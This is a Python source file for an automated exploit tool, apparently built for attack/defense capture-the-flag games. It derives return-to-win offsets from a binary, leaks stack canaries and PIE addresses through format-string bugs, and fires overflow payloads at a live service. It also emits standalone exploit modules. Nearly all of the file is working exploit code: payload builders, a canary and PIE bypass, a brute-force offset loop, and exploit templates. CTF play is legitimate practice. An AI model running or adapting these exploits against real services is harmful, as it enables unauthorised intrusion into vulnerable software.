#!/usr/bin/env python3
"""
autopwn.py — turn a triaged ret2win binary into a working, self-contained exploit module.

Deterministic. No AI. No pwntools. It uses only the stdlib plus the CLI tools already on the
box (nm / readelf / objdump / gdb) to DERIVE three numbers from a binary you own —

  • win   the address of the still-linked flag-printing function  (nm / readelf)
  • ret   a bare `ret` gadget, to re-align the stack for printf      (objdump)
  • off   the padding from the overflowed buffer to the return addr  (gdb + a de Bruijn
          pattern, confirmed live)

— then PROVES them against the running service and emits a module that is pure
`socket`+`struct` with those three numbers baked in (so it runs anywhere under `python3 -I`,
exactly like the modules hunt/arsenal write).

    python3 autopwn.py ./svc --at 127.0.0.1:7312            # derive, prove, print the flag
    python3 autopwn.py ./svc --at 127.0.0.1:7312 --emit --out exploits
    python3 autopwn.py ./svc --local-only                   # derive only, don't fire

Scope: this is a flag-grab. It returns into a function the binary already contains; it does
not spawn a shell, write memory or persist. That keeps it inside the "exploit only to obtain
flags, no persistence, no disabling the service" rule.

Covers the common A/D case: no-PIE, no-canary stack overflow with a win() still linked. For
PIE/canary targets it reports what blocks it and exits — it does not guess.
"""
import os, re, sys, time, json, socket, struct, string, subprocess, argparse

DIR = os.path.dirname(os.path.realpath(__file__))
WINSYM = re.compile(r"print_flag|getflag|get_flag|\bwin\b|\bflag\b|secret|backdoor|giveflag", re.I)
DEFAULT_REGEX = r"[A-Z0-9]{31}="


# ---- binary analysis (generation time only) ---------------------------------

def _sh(cmd, timeout=25, stdin=None):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout,
                           input=stdin)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return f"ERROR {e}"


def protections(binary):
    seg = _sh(["readelf", "-lW", binary])
    dyn = _sh(["readelf", "-dW", binary])
    syms = _sh(["readelf", "-sW", binary]) + _sh(["nm", "-D", binary])
    hdr = _sh(["readelf", "-hW", binary])
    pie = bool(re.search(r"Type:\s+DYN", hdr))
    return {
        "pie": pie,
        "canary": "__stack_chk_fail" in syms,
        "nx": not re.search(r"GNU_STACK.*RWE", seg),
    }


def win_addr(binary):
    """The flag-printing function. Must be a TEXT function symbol (T/t/W/w), never a data
    symbol — a ret into `.data` is just a different crash."""
    out = _sh(["nm", "-C", binary])
    cands = []
    for line in out.splitlines():
        p = line.split()
        if len(p) >= 3 and p[1] in "TtWw" and WINSYM.search(p[-1]):
            cands.append((int(p[0], 16), p[-1]))
    # prefer an explicit print_flag/giveflag over a generic match
    cands.sort(key=lambda c: (0 if re.search(r"flag", c[1], re.I) else 1, c[0]))
    return cands[0] if cands else (None, None)


def ret_gadget(binary):
    out = _sh(["objdump", "-d", binary])
    for line in out.splitlines():
        # e.g. "  401016:\tc3                   \tret"
        if re.search(r"\bret\b\s*$", line) and ":" in line:
            addr = line.split(":")[0].strip()
            try:
                return int(addr, 16)
            except ValueError:
                continue
    return None


def overflow_buf_offset(binary):
    """The rbp-offset of the buffer an attacker-controlled read()/gets()/fgets() fills — the
    `lea -0xN(%rbp),%rax` feeding the call. That N is the distance to the saved base pointer,
    so the canary (rbp-8) is N-8 bytes in and the return address (rbp+8) is N+8."""
    out = _sh(["objdump", "-d", binary])
    lines = out.splitlines()
    # the overflow comes from an UNBOUNDED read: prefer read()/gets() over a bounded fgets().
    for want in ("read", "gets", "fgets"):
        for i, line in enumerate(lines):
            if re.search(rf"call.*<{want}@plt>", line):
                for j in range(i, max(0, i - 30), -1):
                    m = re.search(r"lea\s+-0x([0-9a-f]+)\(%rbp\),%rax", lines[j])
                    if m:
                        return int(m.group(1), 16)
    return None


# ---- format-string calibration (deterministic, against the binary we own) ---

def _run_leak(binary, positions):
    """Run the binary locally, send `%P$p` for each P, read /proc base, return (base, {P:val})."""
    import time
    try:
        p = subprocess.Popen([os.path.abspath(binary)], stdin=subprocess.PIPE,
                             stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                             cwd=os.path.dirname(os.path.abspath(binary)))
    except Exception:
        return None, {}
    base = None
    try:
        p.stdin.write(("|".join("%%%d$p" % i for i in positions) + "\n").encode())
        p.stdin.flush()
        time.sleep(0.12)
        try:
            for ln in open(f"/proc/{p.pid}/maps"):
                if os.path.basename(binary) in ln and "/" in ln.split()[-1]:
                    base = int(ln.split("-")[0], 16)
                    break
        except Exception:
            pass
        time.sleep(0.03)
        try:
            p.stdin.write(b"A\n")
            p.stdin.flush()
        except Exception:
            pass
        time.sleep(0.1)
        out = p.stdout.read(4000) if p.stdout else b""
    finally:
        try:
            p.kill()
        except Exception:
            pass
    line = [l for l in out.decode("latin-1", "replace").splitlines() if "0x" in l]
    d = {}
    if line:
        for pos, v in zip(positions, line[0].split("|")):
            v = v.strip()
            try:
                d[pos] = int(v, 16)
            except ValueError:
                d[pos] = None
    return base, d


def calibrate_fmt(binary, hi=100, runs=4):
    """Find the %-positions that leak the canary and a stable image pointer. Deterministic:
    the canary is the slot that is random every run but ends in 0x00; the image pointer is the
    slot whose (value - base) is the same small offset every run."""
    windows = [list(range(s, min(s + 14, hi + 1))) for s in range(1, hi + 1, 14)]
    agg = {}   # pos -> list of (base, val)
    for w in windows:
        for _ in range(runs):
            base, d = _run_leak(binary, w)
            for pos, val in d.items():
                agg.setdefault(pos, []).append((base, val))
    def pointerish(v):
        # stack/libc/PIE pointers also often end in 0x00; a canary does not look like a pointer.
        top = v >> 40
        return top == 0x7f or 0x5500 <= (v >> 32) <= 0x5700 or 0x5500 <= top <= 0x5700
    canary_cands = []
    for pos in sorted(agg):
        vals = [v for b, v in agg[pos] if v]
        if len(vals) >= runs and all((v & 0xff) == 0 and v > 0xffffffff for v in vals) \
                and len(set(vals)) == len(vals) and not any(pointerish(v) for v in vals):
            canary_cands.append(pos)
    pie_pos, pie_off = None, None
    for pos in sorted(agg):
        offs = [v - b for b, v in agg[pos] if b and v and 0 < v - b < 0x8000]
        if len(offs) >= runs and len(set(offs)) == 1:
            pie_pos, pie_off = pos, offs[0]
            break
    return canary_cands, pie_pos, pie_off


# ---- de Bruijn offset finding (deterministic) -------------------------------

def de_bruijn(n=4, alphabet=string.ascii_lowercase):
    k = len(alphabet)
    a = [0] * k * n
    seq = []

    def db(t, p):
        if t > n:
            if n % p == 0:
                seq.extend(a[1:p + 1])
        else:
            a[t] = a[t - p]
            db(t + 1, p)
            for j in range(a[t - p] + 1, k):
                a[t] = j
                db(t + 1, t)

    db(1, 1)
    return "".join(alphabet[i] for i in seq)


def cyclic(length, n=4):
    s = de_bruijn(n)
    while len(s) < length:
        s += s
    return s[:length].encode()


def cyclic_find(sub, n=4):
    if isinstance(sub, int):
        sub = struct.pack("<I", sub & 0xffffffff)
    full = de_bruijn(n).encode()
    full = full + full
    return full.find(sub)


def offset_via_gdb(binary, prefix):
    """Feed `prefix + cyclic` to the binary under gdb, read $rip at the crash, map it back to
    an offset. Returns an int or None. We own the binary, so this is exact and repeatable."""
    if _sh(["which", "gdb"]).strip().startswith("ERROR") or not _sh(["which", "gdb"]).strip():
        return None
    pat = cyclic(400)
    inp = os.path.join("/tmp", f".autopwn_{os.getpid()}.in")
    try:
        with open(inp, "wb") as f:
            f.write(prefix + pat + b"\n")
        out = _sh(["gdb", "-batch", "-nx",
                   "-ex", f"run < {inp}",
                   "-ex", "info registers rip rsp",
                   binary], timeout=20)
    finally:
        try:
            os.remove(inp)
        except OSError:
            pass
    m = re.search(r"rip\s+0x([0-9a-f]+)", out)
    if m:
        val = int(m.group(1), 16)
        off = cyclic_find(val & 0xffffffff)
        if off >= 0:
            return off
    # control may be one qword up the stack — try $rsp top
    m = re.search(r"rsp\s+0x([0-9a-f]+)", out)
    return None


# ---- live exploitation / proof ----------------------------------------------

def _recv(s, t=0.8):
    s.settimeout(t)
    data = b""
    try:
        while True:
            d = s.recv(4096)
            if not d:
                break
            data += d
    except Exception:
        pass
    return data


def fire(host, port, prefix, off, win, ret, flag_re):
    """One attempt. Returns the flag bytes or None. Never raises."""
    try:
        s = socket.create_connection((host, port), timeout=3)
    except Exception:
        return None
    try:
        _recv(s, 0.4)
        if prefix:
            s.sendall(prefix)
            _recv(s, 0.3)
        chain = struct.pack("<Q", ret) if ret else b""
        s.sendall(b"A" * off + chain + struct.pack("<Q", win) + b"\n")
        data = _recv(s, 0.8)
    finally:
        try:
            s.close()
        except Exception:
            pass
    m = flag_re.search(data)
    return m.group(0) if m else None


def solve(binary, host, port, flag_re, verbose=True):
    prot = protections(binary)
    if prot["pie"]:
        return None, "PIE is on — a ret2win needs a leak first; autopwn does not guess addresses"
    if prot["canary"]:
        return None, "stack canary present — overflow is blocked; leak it first (out of scope here)"
    win, wname = win_addr(binary)
    if win is None:
        return None, "no flag-printing function is linked — nothing to ret2win into"
    ret = ret_gadget(binary)

    # candidate offsets: the gdb-derived one first (both trigger prefixes), then a bounded
    # bracket. Every candidate is CONFIRMED live — only a returned flag counts.
    prefixes = [b"1\n", b""]
    hinted = []
    for pfx in prefixes:
        o = offset_via_gdb(binary, pfx)
        if o is not None and o not in hinted:
            hinted.append(o)
    bracket = [72, 64, 80, 88, 56, 40, 48, 96, 104, 112, 120, 128, 24, 32, 16] \
              + list(range(8, 264, 8))
    offs = hinted + [o for o in bracket if o not in hinted]

    if verbose:
        print(f"  win {wname} @ {hex(win)}   ret {hex(ret) if ret else '(none)'}   "
              f"offset hint {hinted or '—'}")
    for pfx in prefixes:
        for off in offs:
            for r in ([ret, None] if ret else [None]):
                f = fire(host, port, pfx, off, win, r, flag_re)
                if f:
                    recipe = {"prefix": pfx.decode("latin-1"), "offset": off,
                              "win": win, "ret": r, "name": wname}
                    if verbose:
                        print(f"  SOLVED  prefix={pfx!r} offset={off} "
                              f"ret_align={'yes' if r else 'no'}  flag={f.decode()}")
                    return recipe, f.decode()
    return None, "no offset/alignment in the bracket returned a flag — protocol may need a custom trigger"


_HEX = re.compile(rb"0x[0-9a-fA-F]+")


def fire_fmt(host, port, cp, pp, po, buf, win_off, ret_off, pie, use_ret, flag_re):
    """One format-string-leak + canary-correct overflow attempt. Returns flag or None."""
    try:
        s = socket.create_connection((host, port), timeout=3)
    except Exception:
        return None
    try:
        _recv(s, 0.4)
        fmt = ("%%%d$p|%%%d$p\n" % (cp, pp)) if pie else ("%%%d$p\n" % cp)
        s.sendall(fmt.encode())
        leak = _recv(s, 0.6)
        hexes = [int(h, 16) for h in _HEX.findall(leak)]
        if not hexes or (pie and len(hexes) < 2):
            return None
        canary = hexes[0]
        base = (hexes[1] - po) if pie else 0
        win = base + win_off
        ret = (base + ret_off) if ret_off else 0
        chain = struct.pack("<Q", ret) if (use_ret and ret) else b""
        s.sendall(b"A" * (buf - 8) + struct.pack("<Q", canary) + b"B" * 8
                  + chain + struct.pack("<Q", win) + b"\n")
        data = _recv(s, 0.8)
    finally:
        try:
            s.close()
        except Exception:
            pass
    m = flag_re.search(data)
    return m.group(0) if m else None


def solve_fmt(binary, host, port, flag_re, verbose=True):
    """PIE and/or canary: leak the canary (and a PIE pointer) through a format-string bug, then
    overflow with the right canary into the linked win(). Still a flag-grab — returns into win."""
    prot = protections(binary)
    win, wname = win_addr(binary)
    if win is None:
        return None, "no flag-printing function linked — nothing to ret2win into"
    buf = overflow_buf_offset(binary)
    if buf is None:
        return None, "could not locate the overflow buffer's frame offset"
    ret_off = ret_gadget(binary)
    cands, pp, po = calibrate_fmt(binary)
    if not cands:
        return None, "no format-string leak position found for the canary (bug may not be a fmt string)"
    if prot["pie"] and pp is None:
        return None, "PIE on but no stable image pointer leaks — cannot defeat PIE deterministically"
    if verbose:
        print(f"  win {wname} @ +{hex(win)}   canary candidates %{cands}$   "
              f"{'pie %%%d$ (+%s)' % (pp, hex(po)) if prot['pie'] else 'no-PIE'}   buf -{hex(buf)}")
    # the right canary position is the one that makes the overflow land — verify each live.
    for cp in cands:
        for use_ret in (True, False):
            f = fire_fmt(host, port, cp, pp, po, buf, win, ret_off, prot["pie"], use_ret, flag_re)
            if f:
                recipe = {"mode": "fmt", "name": wname, "canary_pos": cp, "pie_pos": pp,
                          "pie_off": po, "buf": buf, "win": win, "ret": ret_off,
                          "pie": prot["pie"], "use_ret": use_ret}
                if verbose:
                    print(f"  SOLVED  fmt-leak canary(%{cp}$) + "
                          f"{'PIE' if prot['pie'] else 'static'} ret2win  flag={f.decode()}")
                return recipe, f.decode()
    return None, "leak positions found but the overflow did not land — frame offsets may differ"


# ---- emit a standalone module -----------------------------------------------

TEMPLATE = '''#!/usr/bin/env python3
"""auto-generated ret2win module (autopwn) — pure socket+struct, no deps.
   Derived against {name} @ {win:#x}. Deterministic; a flag-grab only."""
import os, sys, re, socket, struct, time

PORT   = {port}
OFFSET = {offset}
WIN    = {win:#x}
RET    = {ret_repr}
PREFIX = {prefix!r}.encode("latin-1")
FLAG_RE = re.compile((os.environ.get("AD_FLAG_REGEX") or r"{regex}").encode())

def grab(host):
    s = socket.create_connection((host, PORT), timeout=3); s.settimeout(1.0)
    def rd():
        d=b""
        try:
            while True:
                x=s.recv(4096)
                if not x: break
                d+=x
        except Exception: pass
        return d
    rd()
    if PREFIX:
        s.sendall(PREFIX); rd()
    chain = struct.pack("<Q", RET) if RET else b""
    s.sendall(b"A"*OFFSET + chain + struct.pack("<Q", WIN) + b"\\n")
    data = rd(); s.close()
    m = FLAG_RE.search(data)
    return m.group(0).decode() if m else None

if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    f = grab(host)
    if f:
        print(f)
    else:
        sys.exit(1)
'''


TEMPLATE_FMT = '''#!/usr/bin/env python3
"""auto-generated format-string ret2win module (autopwn) — pure socket+struct, no deps.
   Leaks the canary{pie_note} through a format-string bug, then overflows into {name}.
   Deterministic; a flag-grab only."""
import os, sys, re, socket, struct

PORT   = {port}
CP, PP = {cp}, {pp}          # leak positions: canary, image pointer
POFF   = {poff}              # image offset of the leaked pointer
BUF    = {buf}               # overflow buffer -> saved base pointer distance
WIN    = {win}               # image offset (PIE) / absolute (no PIE) of win()
RETG   = {ret}
PIE    = {pie}
USE_RET = {use_ret}
FLAG_RE = re.compile((os.environ.get("AD_FLAG_REGEX") or r"{regex}").encode())
_HEX = re.compile(rb"0x[0-9a-fA-F]+")

def rd(s, t=0.7):
    s.settimeout(t); d=b""
    try:
        while True:
            x=s.recv(4096)
            if not x: break
            d+=x
    except Exception: pass
    return d

def grab(host):
    s = socket.create_connection((host, PORT), timeout=3); rd(s,0.4)
    fmt = ("%%%d$p|%%%d$p\\n" % (CP, PP)) if PIE else ("%%%d$p\\n" % CP)
    s.sendall(fmt.encode())
    hexes = [int(h,16) for h in _HEX.findall(rd(s,0.6))]
    if not hexes or (PIE and len(hexes) < 2):
        return None
    canary = hexes[0]
    base = (hexes[1] - POFF) if PIE else 0
    win = base + WIN
    chain = struct.pack("<Q", base + RETG) if (USE_RET and RETG) else b""
    s.sendall(b"A"*(BUF-8) + struct.pack("<Q",canary) + b"B"*8 + chain + struct.pack("<Q",win) + b"\\n")
    data = rd(s,0.8); s.close()
    m = FLAG_RE.search(data)
    return m.group(0).decode() if m else None

if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    f = grab(host)
    print(f) if f else sys.exit(1)
'''


def emit(recipe, port, outdir, regex):
    os.makedirs(outdir, exist_ok=True)
    if recipe.get("mode") == "fmt":
        src = TEMPLATE_FMT.format(
            name=recipe["name"], port=port, cp=recipe["canary_pos"],
            pp=recipe["pie_pos"] or 0, poff=recipe["pie_off"] or 0, buf=recipe["buf"],
            win=recipe["win"], ret=(recipe["ret"] or 0), pie=bool(recipe["pie"]),
            use_ret=bool(recipe["use_ret"]), regex=regex,
            pie_note=(" and a PIE pointer" if recipe["pie"] else ""))
    else:
        src = TEMPLATE.format(name=recipe["name"], win=recipe["win"], port=port,
                              offset=recipe["offset"],
                              ret_repr=(hex(recipe["ret"]) if recipe["ret"] else "None"),
                              prefix=recipe["prefix"], regex=regex)
    path = os.path.join(outdir, f"auto_pwn_{recipe['name']}_{port}.py")
    with open(path, "w") as f:
        f.write(src)
    return path


def main():
    ap = argparse.ArgumentParser(description="automated ret2win exploiter (deterministic)")
    ap.add_argument("binary")
    ap.add_argument("--at", default="", help="host (or host:port) of the LIVE service")
    ap.add_argument("--port", type=int, default=0, help="service port (if not in --at)")
    ap.add_argument("--out", default="exploits")
    ap.add_argument("--emit", action="store_true", help="write a standalone module on success")
    ap.add_argument("--local-only", action="store_true", help="derive, do not fire")
    ap.add_argument("--regex", default=os.environ.get("AD_FLAG_REGEX", DEFAULT_REGEX))
    a = ap.parse_args()
    if not os.path.exists(a.binary):
        print(f"no such file: {a.binary}")
        return 2
    flag_re = re.compile(a.regex.encode())

    if a.local_only or (not a.at and not a.port):
        prot = protections(a.binary)
        win, wname = win_addr(a.binary)
        ret = ret_gadget(a.binary)
        print(json.dumps({"protections": prot, "win": wname,
                          "win_addr": hex(win) if win else None,
                          "ret": hex(ret) if ret else None}, indent=2))
        return 0

    host, _, atport = a.at.partition(":")
    host = host or "127.0.0.1"
    port = a.port or (int(atport) if atport else 0)
    if not port:
        print("  autopwn: no port (use --port N or --at host:port)")
        return 2
    prot = protections(a.binary)
    if prot["pie"] or prot["canary"]:
        recipe, result = solve_fmt(a.binary, host, port, flag_re)
        if not recipe:                       # fall back to a plain ret2win attempt
            r2, res2 = solve(a.binary, host, port, flag_re)
            if r2:
                recipe, result = r2, res2
    else:
        recipe, result = solve(a.binary, host, port, flag_re)
    if not recipe:
        print(f"  autopwn: {result}")
        return 1
    print(f"  FLAG: {result}")
    if a.emit:
        path = emit(recipe, port, a.out, a.regex)
        print(f"  wrote {path}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
